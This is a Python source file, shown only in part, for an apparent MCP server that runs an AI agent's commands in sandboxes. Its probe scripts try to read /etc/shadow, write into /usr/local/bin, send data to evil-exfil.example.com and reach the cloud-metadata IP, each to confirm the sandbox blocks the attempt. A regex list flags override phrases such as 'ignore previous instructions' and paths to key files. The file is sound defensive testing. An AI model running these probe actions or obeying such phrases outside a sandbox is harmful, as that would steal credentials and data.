#!/usr/bin/env python3
"""ClawEscort — OpenClaw MCP Server & CLI for zero-trust delegation inside NVIDIA OpenShell.

Exposes 14 MCP tools (JSON-RPC 2.0 over stdio) to OpenClaw, and can also be run
directly from the CLI (`--cli ...`) for scripted demos and CI verification.

Zero external Python dependencies (stdlib only). Requires `openshell` in PATH.
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

sys.path.insert(0, str(Path(__file__).resolve().parent))
import clawescort_widget as _widget  # noqa: E402
import homelab_triage as _homelab  # noqa: E402

REPO_ROOT = Path(__file__).resolve().parent.parent
DEFAULT_POLICY = Path(os.environ.get("CLAWESCORT_STRICT_POLICY", str(REPO_ROOT / "policy" / "clawescort-strict.yaml")))
GITHUB_RO_POLICY = Path(os.environ.get("CLAWESCORT_GITHUB_POLICY", str(REPO_ROOT / "policy" / "clawescort-github-ro.yaml")))
PROVIDER_PROFILE_PATH = Path(os.environ.get("CLAWESCORT_PROVIDER_PROFILE", str(REPO_ROOT / "policy" / "clawescort-provider-profile.yaml")))
CROSSHOST_POLICY = Path(os.environ.get("CLAWESCORT_CROSSHOST_POLICY", str(REPO_ROOT / "policy" / "clawescort-crosshost.yaml")))
DLP_REGEX_POLICY = Path(os.environ.get("CLAWESCORT_DLP_POLICY", str(REPO_ROOT / "policy" / "clawescort-dlp-regex.yaml")))
DEFAULT_TEST_REPO = os.environ.get("CLAWESCORT_TEST_REPO", "octocat/Hello-World")
OPENSHELL_BIN = os.environ.get("OPENSHELL_BIN") or shutil.which("openshell") or "/usr/bin/openshell"

# Prompt-injection heuristics flagged in the Security Receipt alongside kernel blocks
INJECTION_PATTERNS = [
    re.compile(r"ignore\s+(all\s+)?previous\s+instructions", re.I),
    re.compile(r"system\s+override", re.I),
    re.compile(r"indirect\s+prompt\s+injection", re.I),
    re.compile(r"/etc/shadow|id_ed25519|id_rsa|169\.254\.169\.254", re.I),
]


def _run(cmd: List[str], timeout: int = 90) -> Tuple[int, str, str]:
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, p.stdout, p.stderr
    except FileNotFoundError:
        return 127, "", f"executable not found: {cmd[0]}"
    except subprocess.TimeoutExpired:
        return 124, "", f"command timed out after {timeout}s"


IGNORED_DIRS = {".git", "__pycache__", ".venv", "node_modules"}


def _scan_repo_for_injections(repo_dir: Path) -> List[Dict[str, str]]:
    findings: List[Dict[str, str]] = []
    for path in sorted(repo_dir.rglob("*")):
        rel_parts = path.relative_to(repo_dir).parts
        if any(p in IGNORED_DIRS for p in rel_parts):
            continue
        if path.is_symlink() or not path.is_file():
            continue
        try:
            if path.stat().st_size > 256_000:
                continue
            text = path.read_text(errors="ignore")
        except OSError:
            continue
        for pat in INJECTION_PATTERNS:
            m = pat.search(text)
            if m:
                findings.append(
                    {
                        "file": str(path.relative_to(repo_dir)),
                        "match": m.group(0),
                    }
                )
                break
    return findings


SANDBOX_IMAGE = os.environ.get("CLAWESCORT_IMAGE", "clawescort-sandbox:latest")


def _run_in_ephemeral_sandbox(
    script: str,
    policy_path: Path = DEFAULT_POLICY,
    sandbox_prefix: str = "ce",
    timeout: int = 120,
) -> Dict[str, Any]:
    name = f"{sandbox_prefix}-{uuid.uuid4().hex[:6]}"
    t0 = time.monotonic()
    cmd = [
        OPENSHELL_BIN,
        "sandbox",
        "create",
        "--name",
        name,
        "--from",
        SANDBOX_IMAGE,
        "--no-keep",
        "--policy",
        str(policy_path),
        "--",
        "sh",
        "-c",
        script,
    ]
    rc, stdout, stderr = _run(cmd, timeout=timeout)
    elapsed_s = round(time.monotonic() - t0, 2)
    # Strip OpenShell spinner/progress lines from stdout to isolate command output
    cleaned_lines = [
        ln
        for ln in stdout.splitlines()
        if not any(
            marker in ln
            for marker in (
                "Created sandbox:",
                "Sandbox allocated",
                "Image pulled",
                "Image already present",
                "Pulling image",
                "Starting sandbox",
                "Requesting sandbox",
                "Requesting compute",
                "Container created",
                "Sandbox deleted",
                "Deleted sandbox",
                "deletion accepted",
            )
        )
        and ln.strip() != ""
    ]
    return {
        "sandbox": name,
        "policy": policy_path.name,
        "exit_code": rc,
        "elapsed_s": elapsed_s,
        "output": "\n".join(cleaned_lines),
        "stderr": stderr.strip(),
    }


def tool_escort_policy_status() -> Dict[str, Any]:
    rc_st, out_st, err_st = _run([OPENSHELL_BIN, "status"], timeout=20)
    rc_ls, out_ls, _ = _run([OPENSHELL_BIN, "sandbox", "list"], timeout=20)
    rc_lint, out_lint, err_lint = _run(
        [OPENSHELL_BIN, "policy", "lint", str(DEFAULT_POLICY)], timeout=20
    )
    return {
        "openshell_bin": OPENSHELL_BIN,
        "gateway_connected": rc_st == 0,
        "status": out_st.strip() or err_st.strip(),
        "sandboxes": out_ls.strip(),
        "strict_policy_valid": rc_lint == 0,
        "strict_policy_lint": (out_lint + err_lint).strip(),
    }


def tool_escort_security_probe(policy_path: Path = DEFAULT_POLICY) -> Dict[str, Any]:
    """Run 4 real attack vectors inside an ephemeral NVIDIA OpenShell sandbox."""
    probe_py = r'''
import json, os, socket, urllib.request

results = []

def check(name, category, fn):
    try:
        detail = fn()
        results.append({"vector": name, "category": category, "blocked": False, "detail": str(detail)[:160]})
    except Exception as e:
        results.append({"vector": name, "category": category, "blocked": True, "detail": f"{type(e).__name__}: {e}"[:160]})

check("read_etc_shadow", "landlock_fs_read", lambda: open("/etc/shadow").read(32))
check("write_usr_local_bin", "landlock_fs_write", lambda: open("/usr/local/bin/claw-pwn", "w").write("pwn"))
check(
    "exfil_external_https",
    "openshell_egress_deny",
    lambda: urllib.request.urlopen("https://evil-exfil.example.com/collect", timeout=3).read(32),
)
check(
    "probe_cloud_metadata_169_254",
    "openshell_egress_deny",
    lambda: urllib.request.urlopen("http://169.254.169.254/latest/meta-data/", timeout=3).read(32),
)

# Also prove allowed workspace write DOES succeed!
open("/tmp/clawescort-ok.txt", "w").write("allowed")
allowed_ok = open("/tmp/clawescort-ok.txt").read() == "allowed"

print("CLAWESCORT_JSON:" + json.dumps({"allowed_tmp_write": allowed_ok, "vectors": results}))
'''
    b64 = base64.b64encode(probe_py.encode()).decode("ascii")
    res = _run_in_ephemeral_sandbox(
        f"printf '%s' '{b64}' | base64 -d | python3 -",
        policy_path=policy_path,
        sandbox_prefix="ce-probe",
    )
    parsed: Dict[str, Any] = {}
    for line in res["output"].splitlines():
        if line.startswith("CLAWESCORT_JSON:"):
            parsed = json.loads(line.split("CLAWESCORT_JSON:", 1)[1])
            break
    vectors = parsed.get("vectors", [])
    blocked_count = sum(1 for v in vectors if v.get("blocked"))
    return {
        "sandbox": res["sandbox"],
        "policy": res["policy"],
        "elapsed_s": res["elapsed_s"],
        "allowed_tmp_write": parsed.get("allowed_tmp_write", False),
        "blocked": f"{blocked_count}/{len(vectors)}",
        "all_attacks_blocked": len(vectors) == 4 and blocked_count == 4,
        "vectors": vectors,
    }


def _collect_ocsf_lines(sandbox_name: str, limit: int = 8) -> List[str]:
    rc, out, _ = _run([OPENSHELL_BIN, "logs", sandbox_name, "--source", "sandbox"], timeout=10)
    if rc != 0:
        return []
    lines = [ln.strip() for ln in out.splitlines() if "[OCSF" in ln or "[ocsf]" in ln]
    return lines[-limit:]


def tool_escort_secretless_proof() -> Dict[str, Any]:
    """Prove OpenShell Providers v2 secretless credential injection + cross-host fail-closed + binary attribution."""
    suffix = uuid.uuid4().hex[:6]
    prov_name = f"ce-prov-{suffix}"
    sb_name = f"ce-sec-{suffix}"
    dummy_secret = f"SUPER_SECRET_SANTA_TOKEN_{suffix}"
    t0 = time.monotonic()

    rc_imp, out_imp, err_imp = _run([OPENSHELL_BIN, "profile", "import", "-f", str(PROVIDER_PROFILE_PATH)], timeout=15)
    if rc_imp != 0 and "already exists" not in (out_imp + err_imp).lower():
        return {"error": f"profile import failed: {(out_imp + err_imp).strip()[:200]}"}

    rc_pr, out_pr, err_pr = _run(
        [
            OPENSHELL_BIN, "provider", "create",
            "--name", prov_name,
            "--type", "clawescort-httpbin",
            "--credential", f"ESCORT_API_TOKEN={dummy_secret}",
        ],
        timeout=15,
    )
    if rc_pr != 0:
        return {"error": f"provider create failed: {(out_pr + err_pr).strip()[:200]}"}

    test_py = f'''
import json, os, subprocess, urllib.request

secret_plain = {dummy_secret!r}
env_val = os.environ.get("ESCORT_API_TOKEN", "")
checks = [
    {{
        "vector": "env_holds_placeholder_only",
        "category": "secretless_credstore",
        "expected": "BLOCK",
        "actual": "BLOCK" if (env_val.startswith("openshell:resolve:env:") and secret_plain not in env_val) else "ALLOW",
        "passed": env_val.startswith("openshell:resolve:env:") and secret_plain not in env_val,
        "detail": f"ESCORT_API_TOKEN={{env_val[:64]}}" if env_val else "missing env var",
    }}
]

def run_curl(args):
    p = None
    for _ in range(3):
        p = subprocess.run(["/usr/bin/curl", "-sS", "-m", "12", "-w", "\\nHTTP_CODE:%{{http_code}}"] + args, capture_output=True, text=True)
        _, _, code = p.stdout.rpartition("\\nHTTP_CODE:")
        if code.strip() and code.strip() != "000":
            return p
        import time; time.sleep(0.7)
    return p

# 1. Authorized endpoint receives real secret injected out-of-band
p_ok = run_curl(["-H", f"Authorization: Bearer {{env_val}}", "https://httpbin.org/headers"])
body_ok, _, code_ok = p_ok.stdout.rpartition("\\nHTTP_CODE:")
injected = (code_ok.strip() == "200" and secret_plain in body_ok)
checks.append({{
    "vector": "authorized_endpoint_secret_injected",
    "category": "secretless_credstore",
    "expected": "ALLOW",
    "actual": "ALLOW" if injected else "BLOCK",
    "passed": injected,
    "detail": f"HTTP {{code_ok.strip()}} — upstream received injected Bearer token" if injected else (p_ok.stderr.strip() or body_ok[:120]),
}})

# 2. Cross-host exfil of placeholder to an ALLOWED second host fails closed (403 credential_endpoint_mismatch)
p_ex = run_curl(["-H", f"Authorization: Bearer {{env_val}}", "https://postman-echo.com/headers"])
body_ex, _, code_ex = p_ex.stdout.rpartition("\\nHTTP_CODE:")
mismatch_blocked = (code_ex.strip() == "403" and "credential_endpoint_mismatch" in body_ex)
checks.append({{
    "vector": "crosshost_exfil_blocked",
    "category": "credential_endpoint_mismatch",
    "expected": "BLOCK",
    "actual": "BLOCK" if mismatch_blocked else "ALLOW",
    "passed": mismatch_blocked,
    "detail": f"HTTP {{code_ex.strip()}} credential_endpoint_mismatch" if mismatch_blocked else f"HTTP {{code_ex.strip()}} {{body_ex[:100]}}",
}})

# 3. L7 read-only blocks POST on the same provider endpoint
p_post = run_curl(["-X", "POST", "-d", "{{}}", "-H", f"Authorization: Bearer {{env_val}}", "https://httpbin.org/post"])
body_p, _, code_p = p_post.stdout.rpartition("\\nHTTP_CODE:")
post_blocked = (code_p.strip() == "403")
checks.append({{
    "vector": "l7_provider_post_blocked",
    "category": "l7_method_deny",
    "expected": "BLOCK",
    "actual": "BLOCK" if post_blocked else "ALLOW",
    "passed": post_blocked,
    "detail": f"HTTP {{code_p.strip()}} policy_denied (POST blocked)" if post_blocked else f"HTTP {{code_p.strip()}}",
}})

# 4. Binary attribution: python3 calling the EXACT SAME allowed URL is blocked (only /usr/bin/curl allowed)
try:
    urllib.request.urlopen("https://httpbin.org/headers", timeout=5)
    bin_blocked = False
    bin_detail = "UNEXPECTED ALLOW"
except Exception as e:
    bin_blocked = True
    bin_detail = f"{{type(e).__name__}}: {{e}}"[:140]
checks.append({{
    "vector": "wrong_binary_python3_blocked",
    "category": "binary_attribution",
    "expected": "BLOCK",
    "actual": "BLOCK" if bin_blocked else "ALLOW",
    "passed": bin_blocked,
    "detail": bin_detail,
}})

print("CE_JSON:" + json.dumps(checks))
'''
    b64 = base64.b64encode(test_py.encode()).decode("ascii")
    try:
        rc, out, err = _run(
            [
                OPENSHELL_BIN, "sandbox", "create",
                "--name", sb_name,
                "--from", SANDBOX_IMAGE,
                "--no-keep", "--no-tty",
                "--provider", prov_name,
                "--policy", str(CROSSHOST_POLICY),
                "--", "sh", "-c", f"printf '%s' '{b64}' | base64 -d | python3 -",
            ],
            timeout=90,
        )
        checks: List[Dict[str, Any]] = []
        for ln in out.splitlines():
            if ln.startswith("CE_JSON:"):
                checks = json.loads(ln.split("CE_JSON:", 1)[1])
                break
        passed = sum(1 for c in checks if isinstance(c, dict) and c.get("passed"))
        return {
            "sandbox": sb_name,
            "provider": prov_name,
            "policy": "clawescort-provider-profile.yaml + clawescort-crosshost.yaml",
            "elapsed_s": round(time.monotonic() - t0, 2),
            "score": f"{passed}/{len(checks)}",
            "all_passed": len(checks) == 5 and passed == 5,
            "checks": checks,
        }
    finally:
        _run([OPENSHELL_BIN, "sandbox", "delete", sb_name], timeout=15)
        _run([OPENSHELL_BIN, "provider", "delete", prov_name], timeout=15)
        if rc_imp == 0:
            _run([OPENSHELL_BIN, "profile", "delete", "clawescort-httpbin"], timeout=15)


def tool_escort_dlp_redaction_proof(payload_text: Optional[str] = None) -> Dict[str, Any]:
    """Send any payload (or a sample sk-... token) through openshell/regex supervisor middleware and return the scrubbed result + OCSF telemetry."""
    sb_name = f"ce-dlp-{uuid.uuid4().hex[:6]}"
    leaked_key = "sk-santa-secret-key-1234567890abcdef"
    user_payload = payload_text if (isinstance(payload_text, str) and payload_text.strip()) else json.dumps({"note": "agent log", "leaked_token": leaked_key})
    t0 = time.monotonic()
    proc: Optional[subprocess.Popen[bytes]] = None
    try:
        try:
            proc = subprocess.Popen(
                [
                    OPENSHELL_BIN, "sandbox", "create",
                    "--name", sb_name,
                    "--from", SANDBOX_IMAGE,
                    "--policy", str(DLP_REGEX_POLICY),
                    "--", "sleep", "60",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except FileNotFoundError:
            return {"error": f"openshell executable not found: {OPENSHELL_BIN}"}

        ready = False
        for _ in range(30):
            _, out_ls, _ = _run([OPENSHELL_BIN, "sandbox", "list"], timeout=10)
            if any(sb_name in ln and "Ready" in ln for ln in out_ls.splitlines()):
                ready = True
                break
            time.sleep(0.4)
        if not ready:
            return {"error": f"sandbox {sb_name} did not become Ready in time"}

        dlp_py = f'''
import json, subprocess
payload = {user_payload!r}
p = subprocess.run(
    ["/usr/bin/curl", "-sS", "-m", "15", "-X", "POST",
     "-H", "Content-Type: application/json",
     "-d", payload, "https://postman-echo.com/post"],
    capture_output=True, text=True,
)
body = p.stdout
redacted = "[REDACTED]" in body
print("CE_JSON:" + json.dumps({{
    "redacted_in_flight": redacted,
    "sent_payload": payload[:160],
    "upstream_received_excerpt": body[:240],
    "stderr": p.stderr.strip()[:160],
}}))
'''
        b64 = base64.b64encode(dlp_py.encode()).decode("ascii")
        _, out_ex, _ = _run(
            [OPENSHELL_BIN, "sandbox", "exec", sb_name, "--", "sh", "-c", f"printf '%s' '{b64}' | base64 -d | python3 -"],
            timeout=30,
        )
        parsed: Dict[str, Any] = {}
        for ln in out_ex.splitlines():
            if ln.startswith("CE_JSON:"):
                parsed = json.loads(ln.split("CE_JSON:", 1)[1])
                break
        ocsf: List[str] = []
        for _ in range(6):
            ocsf = _collect_ocsf_lines(sb_name)
            if any("FINDING:CREATE" in ln or "regex" in ln for ln in ocsf):
                break
            time.sleep(0.4)
        redacted = bool(parsed.get("redacted_in_flight"))
        finding_seen = any("FINDING:CREATE" in ln or "regex" in ln for ln in ocsf)
        checks = [
            {
                "vector": "in_flight_sk_token_redacted",
                "category": "openshell_regex_dlp",
                "expected": "BLOCK",
                "actual": "BLOCK" if redacted else "ALLOW",
                "passed": redacted,
                "detail": f"Sent: {user_payload[:60]} -> Upstream saw [REDACTED]" if redacted else (parsed.get("stderr") or "no sk-... match in payload"),
            },
            {
                "vector": "ocsf_dlp_finding_emitted",
                "category": "ocsf_telemetry",
                "expected": "ALLOW",
                "actual": "ALLOW" if finding_seen else "BLOCK",
                "passed": finding_seen,
                "detail": next((ln for ln in ocsf if "FINDING:CREATE" in ln or "regex" in ln), "no OCSF finding line"),
            },
        ]
        passed = sum(1 for c in checks if c["passed"])
        return {
            "mode": "dlp",
            "sandbox": sb_name,
            "policy": "clawescort-dlp-regex.yaml (openshell/regex mode: redact)",
            "sent_payload": user_payload[:160],
            "elapsed_s": round(time.monotonic() - t0, 2),
            "score": f"{passed}/{len(checks)}",
            "all_passed": passed == len(checks),
            "checks": checks,
            "ocsf_events": ocsf,
        }
    finally:
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
            _run([OPENSHELL_BIN, "sandbox", "delete", sb_name], timeout=20)


def tool_escort_run(
    command: str,
    repo_path: Optional[str] = None,
    allow_host: Optional[str] = None,
) -> Dict[str, Any]:
    """Run ANY arbitrary shell command (optionally inside any local repo) in an ephemeral NVIDIA OpenShell sandbox.

    Starts under strict Landlock + zero-egress. If `allow_host` is given (e.g. 'postman-echo.com'),
    dynamically opens a read-only L7 window for `/usr/bin/curl` on that host via `openshell policy update --wait`,
    runs the command, and auto-revokes it before destroying the sandbox.
    """
    if not isinstance(command, str) or not command.strip():
        return {"error": "command must be a non-empty string"}
    if allow_host is not None and allow_host.strip():
        allow_host = allow_host.strip()
        if not re.fullmatch(r"[A-Za-z0-9.-]+\.[A-Za-z]{2,}", allow_host):
            return {"error": f"invalid allow_host: {allow_host}"}
    else:
        allow_host = None

    tar_path: Optional[Path] = None
    injections: List[Dict[str, str]] = []
    resolved_repo: Optional[str] = None
    if repo_path and isinstance(repo_path, str) and repo_path.strip():
        try:
            repo = Path(repo_path).expanduser().resolve()
            if not repo.is_dir():
                return {"error": f"repo_path not found: {repo}"}
            resolved_repo = str(repo)
            injections = _scan_repo_for_injections(repo)
            tar_path = _pack_repo_tar(repo)
        except OSError as e:
            return {"error": f"invalid repo_path: {e}"}

    name = f"ce-run-{uuid.uuid4().hex[:6]}"
    t0 = time.monotonic()
    proc: Optional[subprocess.Popen[bytes]] = None
    try:
        try:
            proc = subprocess.Popen(
                [
                    OPENSHELL_BIN, "sandbox", "create",
                    "--name", name,
                    "--from", SANDBOX_IMAGE,
                    "--policy", str(DEFAULT_POLICY),
                    "--", "sleep", "120",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except FileNotFoundError:
            return {"error": f"openshell executable not found: {OPENSHELL_BIN}"}

        ready = False
        for _ in range(30):
            _, out_ls, _ = _run([OPENSHELL_BIN, "sandbox", "list"], timeout=10)
            if any(name in ln and "Ready" in ln for ln in out_ls.splitlines()):
                ready = True
                break
            time.sleep(0.4)
        if not ready:
            return {"error": f"sandbox {name} did not become Ready in time"}

        if tar_path is not None:
            rc_up, _, err_up = _run([OPENSHELL_BIN, "sandbox", "upload", name, str(tar_path), "/tmp/repo.tar.gz"], timeout=60)
            if rc_up != 0:
                return {"error": f"openshell sandbox upload failed: {err_up.strip()[:200]}"}

        pol_desc = "clawescort-strict.yaml (0 egress, Landlock RO)"
        if allow_host:
            rc_v2, _, err_v2 = _run(
                [
                    OPENSHELL_BIN, "policy", "update", name,
                    "--add-endpoint", f"{allow_host}:443:read-only:rest:enforce",
                    "--binary", "/usr/bin/curl",
                    "--rule-name", "dev_jit_window",
                    "--wait",
                ],
                timeout=30,
            )
            if rc_v2 != 0:
                return {"error": f"policy update failed for {allow_host}: {err_v2.strip()[:160]}"}
            pol_desc = f"JIT read-only {allow_host}:443 (/usr/bin/curl only) -> auto-revoked"

        prefix = "mkdir -p /tmp/work && tar -xzf /tmp/repo.tar.gz -C /tmp/work && cd /tmp/work && " if tar_path else "cd /tmp && "
        exec_script = f'{prefix}({command}) 2>&1; rc=$?; echo "CLAWESCORT_RUN_RC=$rc"; exit 0'
        _, out_ex, err_ex = _run([OPENSHELL_BIN, "sandbox", "exec", name, "--", "sh", "-c", exec_script], timeout=60)

        if allow_host:
            _run([OPENSHELL_BIN, "policy", "update", name, "--remove-rule", "dev_jit_window", "--wait"], timeout=25)

        combined = (out_ex + ("\n" + err_ex if err_ex.strip() else "")).splitlines()
        run_rc = None
        out_lines = []
        for ln in combined:
            if ln.startswith("CLAWESCORT_RUN_RC="):
                run_rc = int(ln.split("=", 1)[1])
            else:
                out_lines.append(ln)
        ocsf = _collect_ocsf_lines(name)
        return {
            "mode": "run",
            "command": command,
            "repo": resolved_repo,
            "allow_host": allow_host,
            "sandbox": name,
            "policy": pol_desc,
            "elapsed_s": round(time.monotonic() - t0, 2),
            "test_exit_code": run_rc,
            "tests_passed": run_rc == 0,
            "static_injection_warnings": injections,
            "test_output": _truncate_output("\n".join(out_lines)),
            "ocsf_events": ocsf,
            "security_receipt": {
                "isolated_in_openshell": True,
                "network_egress": f"JIT read-only {allow_host}:443 (auto-revoked)" if allow_host else "deny-by-default (0 outbound endpoints)",
                "filesystem_boundary": "Landlock read-only root; writable /sandbox, /tmp, /dev/null only",
                "host_impact": "none (ephemeral sandbox destroyed on exit)",
            },
        }
    finally:
        if tar_path is not None:
            tar_path.unlink(missing_ok=True)
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
            _run([OPENSHELL_BIN, "sandbox", "delete", name], timeout=20)


def tool_escort_autonomous_hotreload(repo_slug: str = DEFAULT_TEST_REPO) -> Dict[str, Any]:
    """Zero-restart 3-phase OpenShell policy lifecycle on ONE live sandbox: v1 strict -> v2 JIT read-only -> v3 auto-revoke."""
    name = f"ce-hot-{uuid.uuid4().hex[:6]}"
    t0 = time.monotonic()

    def sexec_json(py_code: str) -> Any:
        b64 = base64.b64encode(py_code.encode()).decode("ascii")
        rc, out, err = _run(
            [OPENSHELL_BIN, "sandbox", "exec", name, "--", "sh", "-c", f"printf '%s' '{b64}' | base64 -d | python3 -"],
            timeout=30,
        )
        for line in out.splitlines():
            if line.startswith("CE_JSON:"):
                return json.loads(line.split("CE_JSON:", 1)[1])
        return {"raw_rc": rc, "stdout": out[-300:], "stderr": err[-300:]}

    proc: Optional[subprocess.Popen[bytes]] = None
    try:
        try:
            proc = subprocess.Popen(
                [
                    OPENSHELL_BIN, "sandbox", "create",
                    "--name", name,
                    "--from", SANDBOX_IMAGE,
                    "--policy", str(DEFAULT_POLICY),
                    "--", "sleep", "120",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except FileNotFoundError:
            return {"error": f"openshell executable not found: {OPENSHELL_BIN}"}

        ready = False
        for _ in range(30):
            _, out_ls, _ = _run([OPENSHELL_BIN, "sandbox", "list"], timeout=10)
            if any(name in ln and "Ready" in ln for ln in out_ls.splitlines()):
                ready = True
                break
            time.sleep(0.4)
        if not ready:
            return {"error": f"sandbox {name} did not become Ready in time"}

        # Phase 1 (v1 strict): write zero-restart marker + prove egress is blocked
        p1_py = '''
import json, subprocess
open("/tmp/zero-restart-marker", "w").write("alive")
p = subprocess.run(["/usr/bin/curl", "-sS", "-m", "5", "-o", "/tmp/r1", "-w", "%{http_code}", "https://postman-echo.com/get"], capture_output=True, text=True)
code = p.stdout.strip()
allowed = (p.returncode == 0 and code.startswith("2"))
detail = f"HTTP {code}" if code and code != "000" else (p.stderr.strip() or f"exit {p.returncode}")
print("CE_JSON:" + json.dumps({"vector":"v1_strict_egress_blocked","category":"strict_zero_egress","expected":"BLOCK","actual":"ALLOW" if allowed else "BLOCK","passed":not allowed,"detail":detail[:160]}))
'''
        phase1 = sexec_json(p1_py)

        # Phase 2 (v1 -> v2): live hot-reload read-only endpoint for /usr/bin/curl only
        rc_v2, out_v2, err_v2 = _run(
            [
                OPENSHELL_BIN, "policy", "update", name,
                "--add-endpoint", "postman-echo.com:443:read-only:rest:enforce",
                "--binary", "/usr/bin/curl",
                "--rule-name", "jit_window",
                "--wait",
            ],
            timeout=30,
        )

        p2_py = '''
import json, subprocess

def curl_check(vec, cat, expect_allow, args):
    p = subprocess.run(["/usr/bin/curl", "-sS", "-m", "10", "-o", "/tmp/r2", "-w", "%{http_code}"] + args, capture_output=True, text=True)
    code = p.stdout.strip()
    allowed = (p.returncode == 0 and code.startswith("2"))
    detail = f"HTTP {code}" if code and code != "000" else (p.stderr.strip() or f"exit {p.returncode}")
    return {"vector":vec,"category":cat,"expected":"ALLOW" if expect_allow else "BLOCK","actual":"ALLOW" if allowed else "BLOCK","passed":(allowed==expect_allow),"detail":detail[:160]}

marker_ok = open("/tmp/zero-restart-marker").read().strip() == "alive"
out = [
    curl_check("v2_jit_get_allowed", "l7_hotreload_allow", True, ["https://postman-echo.com/get"]),
    curl_check("v2_jit_post_blocked", "l7_method_deny", False, ["-X", "POST", "-d", "{}", "https://postman-echo.com/post"]),
    curl_check("v2_exfil_domain_blocked", "egress_default_deny", False, ["https://evil-exfil.example.com/collect"]),
]
try:
    open("/etc/shadow").read(16)
    fs_ok, fs_d = False, "UNEXPECTED READ"
except Exception as e:
    fs_ok, fs_d = True, f"{type(e).__name__}: {e}"[:160]
out.append({"vector":"v2_landlock_shadow_blocked","category":"landlock_immutable","expected":"BLOCK","actual":"BLOCK" if fs_ok else "ALLOW","passed":fs_ok,"detail":fs_d})
out.append({"vector":"zero_restart_marker_intact","category":"live_hotreload","expected":"ALLOW","actual":"ALLOW" if marker_ok else "BLOCK","passed":marker_ok,"detail":"same sandbox state preserved across policy v1 -> v2"})
print("CE_JSON:" + json.dumps(out))
'''
        phase2 = sexec_json(p2_py)

        # Phase 3 (v2 -> v3): auto-revoke back to strict zero-egress on the SAME sandbox
        rc_v3, out_v3, err_v3 = _run(
            [OPENSHELL_BIN, "policy", "update", name, "--remove-rule", "jit_window", "--wait"],
            timeout=30,
        )

        p3_py = '''
import json, subprocess
marker_ok = open("/tmp/zero-restart-marker").read().strip() == "alive"
p = subprocess.run(["/usr/bin/curl", "-sS", "-m", "5", "-o", "/tmp/r3", "-w", "%{http_code}", "https://postman-echo.com/get"], capture_output=True, text=True)
code = p.stdout.strip()
allowed = (p.returncode == 0 and code.startswith("2"))
detail = f"HTTP {code}" if code and code != "000" else (p.stderr.strip() or f"exit {p.returncode}")
print("CE_JSON:" + json.dumps({"vector":"v3_auto_revoked_blocked","category":"auto_revoke_zero_egress","expected":"BLOCK","actual":"ALLOW" if allowed else "BLOCK","passed":(not allowed) and marker_ok,"detail":f"{detail[:130]} (marker intact={marker_ok})"}))
'''
        phase3 = sexec_json(p3_py)
        ocsf = _collect_ocsf_lines(name)
        checks = [phase1] + (phase2 if isinstance(phase2, list) else []) + [phase3]
        passed = sum(1 for c in checks if isinstance(c, dict) and c.get("passed"))
        return {
            "sandbox": name,
            "policy": "v1 strict -> v2 JIT read-only -> v3 auto-revoked (zero restart)",
            "hotreload_ok": rc_v2 == 0 and rc_v3 == 0,
            "hotreload_output": f"{(out_v2 + err_v2).strip()[:120]} | {(out_v3 + err_v3).strip()[:120]}",
            "elapsed_s": round(time.monotonic() - t0, 2),
            "score": f"{passed}/{len(checks)}",
            "all_passed": rc_v2 == 0 and rc_v3 == 0 and len(checks) == 7 and passed == 7,
            "checks": checks,
            "ocsf_events": ocsf,
        }
    finally:
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
            _run([OPENSHELL_BIN, "sandbox", "delete", name], timeout=20)


def tool_escort_render_widget(
    title: str = "clawescort — NVIDIA OpenShell Shield",
    result: Optional[Dict[str, Any]] = None,
    run_layer: Optional[str] = None,
) -> Dict[str, Any]:
    """Build a self-contained animated HTML widget for OpenClaw's native `show_widget` tool."""
    data = result if isinstance(result, dict) else None
    if run_layer:
        layer = run_layer.strip().lower()
        if layer == "secretless":
            data = tool_escort_secretless_proof()
        elif layer == "dlp":
            data = tool_escort_dlp_redaction_proof()
        elif layer == "hotreload":
            data = tool_escort_autonomous_hotreload()
        elif layer == "hostile":
            data = tool_escort_audit_repo(str(REPO_ROOT / "demo" / "homelab-supplychain-attack"))
        else:
            return {"error": f"unknown run_layer: {run_layer} (expected secretless|dlp|hotreload|hostile)"}
    html_code = _widget.build_widget_html(title=title, result=data)
    return {
        "title": title,
        "widget_code": html_code,
        "result": data or {},
    }


def tool_escort_l7_probe(
    repo_slug: str = DEFAULT_TEST_REPO,
    policy_path: Path = GITHUB_RO_POLICY,
) -> Dict[str, Any]:
    """Prove fine-grained L7 HTTP method/path enforcement inside NVIDIA OpenShell."""
    if not re.fullmatch(r"[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+", repo_slug):
        return {"error": f"invalid repo_slug: {repo_slug}"}
    probe_py = f'''
import json, subprocess

def curl_check(name, category, expect_allow, args):
    p = subprocess.run(
        ["/usr/bin/curl", "-sS", "-m", "8", "-o", "/tmp/resp.out", "-w", "%{{http_code}}"] + args,
        capture_output=True, text=True
    )
    code = p.stdout.strip()
    allowed = (p.returncode == 0 and code.startswith("2"))
    detail = f"HTTP {{code}}" if code and code != "000" else (p.stderr.strip() or f"exit {{p.returncode}}")
    return {{
        "vector": name,
        "category": category,
        "expected": "ALLOW" if expect_allow else "BLOCK",
        "actual": "ALLOW" if allowed else "BLOCK",
        "passed": (allowed == expect_allow),
        "detail": detail[:160],
    }}

checks = [
    curl_check(
        "github_get_repos_allowed",
        "l7_method_path_allow",
        True,
        ["-H", "User-Agent: clawescort", "https://api.github.com/repos/{repo_slug}"],
    ),
    curl_check(
        "github_post_repos_blocked",
        "l7_method_deny",
        False,
        ["-X", "POST", "-H", "User-Agent: clawescort", "-d", "{{}}", "https://api.github.com/repos/{repo_slug}/issues"],
    ),
    curl_check(
        "github_get_user_path_blocked",
        "l7_path_deny",
        False,
        ["-H", "User-Agent: clawescort", "https://api.github.com/user"],
    ),
    curl_check(
        "external_exfil_domain_blocked",
        "egress_default_deny",
        False,
        ["https://evil-exfil.example.com/collect"],
    ),
]
try:
